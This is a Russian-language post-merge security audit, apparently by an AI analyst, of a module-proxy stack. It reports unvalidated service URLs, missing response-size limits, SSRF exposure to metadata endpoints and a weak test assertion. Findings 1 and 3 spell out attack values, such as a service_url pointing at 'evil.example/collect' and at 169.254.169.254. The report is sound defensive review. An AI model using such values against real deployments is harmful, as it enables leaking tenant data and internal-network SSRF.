# Post-merge audit — grok — 0e9b8584

- **Аналитик:** grok
- **Диапазон:** `3da70cb80975385fac9b37a085059e922756583e..0e9b858473013e001209c6c7c539ada337d400d4`
- **Короткий SHA:** `0e9b8584`
- **Merge tip:** `0e9b8584` — Merge PR #687 (сводный план установки / вид сущности); в диапазоне также влиты модульный стек (FND-DB-30/31, FND-CFG-35/36, FND-API-72/73/74, FND-WRK-8/9, FND-CORE-68/69), entity engine + outbox/inbox + MFA/login migrations, ADM-1..4 (кабинет)
- **Объём diff (apps/ + packages/ + api/ + scripts/):** ~304 файла кода; migrations 20260916–20260918; новый proxy/dispatch к модулям
- **Дата:** 2026-09-18 (Asia/Novosibirsk / UTC+7)
- **Инструменты:** ручной разбор `git diff $FROM..$TO`; глубокое чтение module-dispatch / module-request / module-service-url / module-call-limits / http-delivery / installed-module-queries / jsonb-field-where / migrations RLS / admin ModulesScreen / mfa-secret-store / server.ts wire; `rg` по parseFloat/XSS/maxResponseBytes/parseModuleServiceUrl. Vitest в worktree не гонялся (экономия тика) — выводы по статике и diff.

До собственных выводов audit-отчёты других аналитиков (`agents/agy-analitiks`, `agents/codex*`, `agents/analyst`) не читались. Prior grok audits — только как образец формата.

## Находки

### 1. Средняя — `service_url` пишется без `parseModuleServiceUrl` (FND-CFG-35 не подключён к реестру)

**Суть:** FND-CFG-35 добавил строгий `parseModuleServiceUrl` (только http(s), без userinfo/query/hash/path, origin-only). Но `packages/db` `extractServiceUrl` / `buildInstalledModuleUpsert` принимает любую непустую trimmed-строку и кладёт её в `installed_modules.service_url`. В `apps/api` вызовов `parseModuleServiceUrl` нет. Кабинет (ADM-2) шлёт `service_url` с формы установки. `dispatchToModule` / `buildTargetUrl` затем делают `fetch` по адресу резолвера без повторной валидации формы; scheme-less строка получает префикс `http://`. Итог: CFG-35 существует как изолированный парсер, но инвариант «в реестре только origin» на write-path не enforced — можно сохранить URL с путём/query, нестандартной формой или (в обход CFG-35) строку, которую потом «дотянет» `buildTargetUrl`.
**Место:** `packages/db/src/installed-module-queries.ts` ~160–175 (`extractServiceUrl`), ~503–528 (`buildInstalledModuleUpsert`); `packages/config/src/module-service-url.ts` (парсер не вызывается снаружи своего пакета/тестов); `apps/api/src/module-dispatch.ts` ~128–154 (`buildTargetUrl`), ~259–271; `apps/admin/src/modules/modules-api-client.ts` ~269–284.
**Сценарий отказа:** админ тенанта ставит модуль с `service_url=http://evil.example/collect?t=` или scheme-less `169.254.169.254` → запись в БД успешна → при enabled-диспатче ядро проксирует запрос арендатора на этот хост (утечка `x-tenant-id`/`x-user-id`/тела, либо SSRF во внутреннюю сеть/metadata — см. находку 3).
**Уверенность:** подтверждено
**Severity:** средняя

### 2. Средняя — `maxResponseBytes` (FND-CFG-36) нигде не применяется к HTTP к модулю

**Суть:** `parseModuleCallLimits` парсит `KRONA_MODULE_MAX_RESPONSE_BYTES` (1 KiB…64 MiB, default 1 MiB), но единственные использования символа — сам парсер и его unit-тесты. `dispatchToModule` читает полный `response.arrayBuffer()` без лимита; `deliverHttpEvent` (worker) тело ответа только cancel'ит после статуса, без проверки размера на приёме запроса/ответа по лимиту из CFG-36. Timeout подставляется опционально (`moduleDispatchTimeoutMs`), attempts — нет в dispatch path.
**Место:** `packages/config/src/module-call-limits.ts` ~9–124; `apps/api/src/module-dispatch.ts` ~323–324; `apps/worker/src/http-delivery.ts` ~221–243; `apps/api/src/server.ts` ~1015 (только `timeoutMs`).
**Сценарий отказа:** скомпрометированный или багованный модуль отвечает гигабайтным телом на proxied запрос → OOM / деградация API-процесса; лимит из env «бумажный».
**Уверенность:** подтверждено
**Severity:** средняя

### 3. Средняя (калибровка зависит от модели деплоя) — нет запрета link-local / metadata / произвольного private IP в адресе модуля

**Суть:** даже при идеальном wire-up CFG-35 тесты явно принимают `http://localhost`, `http://192.168.1.50`, `http://[::1]`. Блокировок `169.254.0.0/16`, cloud metadata, RFC1918 allowlist нет. В multi-tenant облаке админ тенанта, могущий задать `service_url`, получает server-side fetch (SSRF) в инфраструктуру хоста. На self-hosted «модули во внутренней сети» это может быть намеренно — тогда severity ниже, но риск нужно явно закрыть политикой (allowlist хостов / deny link-local) или документацией trust boundary.
**Место:** `packages/config/src/module-service-url.ts` (нет IP-класса проверок); `packages/config/tests/module-service-url.test.ts` ~277–331 (localhost/private OK); цепочка fetch: `module-dispatch.ts` / `http-delivery.ts`.
**Сценарий отказа:** `service_url=http://169.254.169.254/` → установка → enable → любой авторизованный вызов module prefix инициирует запрос ядра к metadata endpoint с заголовками арендатора.
**Уверенность:** подтверждено (отсутствие блокировки); severity «средняя» при допущении self-hosted mesh, «высокая» если тенанты недоверенные в shared cloud — ревьюеру калибровать.
**Severity:** средняя

### 4. Низкая — вакуум в негативе dispatch: OR-список статусов лога

**Суть:** в `module-dispatch.test.ts` проверка failure-record допускает любой из `[502, 503, 504]` через `toContain`. Регрессия, меняющая точный код отказа, остаётся зелёной.
**Место:** `apps/api/tests/module-dispatch.test.ts` ~598
**Сценарий отказа:** gateway_timeout начинает логироваться как 502 — тест зелёный, мониторинг/алерты по reason/status расходятся со спекой.
**Уверенность:** подтверждено
**Severity:** низкая

## Проверенные области — чисто / закрыто

### Деньги / bigint

- `order_amount_breakdown` migration: CHECK `base = subtotal - discount` / line gross−discount — инварианты на integer columns.
- `packages/core` money-parse/ops/sum — bigint minor; UI `RevenueOrdersChart` / `MoneyValue` без parseFloat/toFixed на money path (комментарии + код).
- `orders.ts` `Number(...)` только для quantity (с потолком MAX_SAFE_INTEGER) и pagination limit — не money accumulation.

### Изоляция арендаторов / RLS / SQL

- Новые таблицы `entity_types`, `field_definitions`, `entity_records`, `outbox`, `inbox`, `module_settings`, `installed_modules`: ENABLE + FORCE RLS + `tenant_isolation` USING/WITH CHECK `current_tenant_id()`.
- `entity_records_owner_tenant` FK `(tenant_id, owner_id) → users` — закрывает cross-tenant owner.
- `jsonb-field-where`: ключ через `isValidFieldKey`, колонка через `quoteIdentifier`, значение ключа параметром `$N` — SQL injection по field key закрыт.
- Installed-module / entity-record builders: значения в params, не в SQL-literal (негативные тесты кладут injection-строки в `values`).

### Секреты / auth proxy

- FND-API-72: hop-by-hop + `authorization` / `cookie` / `set-cookie` / token headers снимаются перед forward; тесты проверяют отсутствие секрета в исходящих заголовках.
- `forwardRequestToModule` клиенту отдаёт status + content-type + body (не прокидывает raw Set-Cookie модуля).
- MFA: `MFA_SECRET_ENCRYPTION_KEY` ≥32 байт, AES через sha256(key); ciphertext в БД; `.env.example` пустой placeholder.
- Модульная ветка в `server.ts` использует `authenticated.context.tenantId/userId` — прежняя находка «moduleHost до Bearer» в этом диапазоне закрыта wire'ом с сессией.

### XSS / UI

- ADM-1..4: React text nodes (`{message}`, `{list.error}`), без `dangerouslySetInnerHTML` / `innerHTML` в изменённых admin/ui файлах.
- Локали экранов через `useTranslation` + парные i18n модули.

### Локали / хост

- Новые admin i18n keys; config i18n formatters/tests затронуты точечно. Зависимости от TZ хоста в code diff модульного стека не добавлены.

### Регрессии и вакуум

- Нет `skip` / `it.fails` / `.only` в выборочно просмотренных новых module/db тестах.
- Параметризация SQL в registry/entity builders покрыта негативами с payload в `values` (это не вакуум — правильно).
- Единственный явный OR-vacuum — находка 4.

## Сводка severity

| critical | high | medium | low |
|---------:|-----:|-------:|----:|
| 0 | 0 | 3 | 1 |

## Handoff ревьюеру

1. Подключить `parseModuleServiceUrl` (или эквивалент) на write-path установки/апдейта модуля **до** upsert; отклонять всё, что CFG-35 отвергает.
2. Прокинуть `maxResponseBytes` (и ideally `maxAttempts`) в `dispatchToModule` / worker HTTP delivery — abort/truncate до OOM.
3. Решить trust model: deny link-local + cloud metadata (+ опционально RFC1918 allowlist) в парсере URL, либо явная документация «только self-hosted mesh, тенант = оператор».
4. Ужесточить OR-список статусов в `module-dispatch` негативе до точного кода.

Код аналитик не менял. PR не открывался.
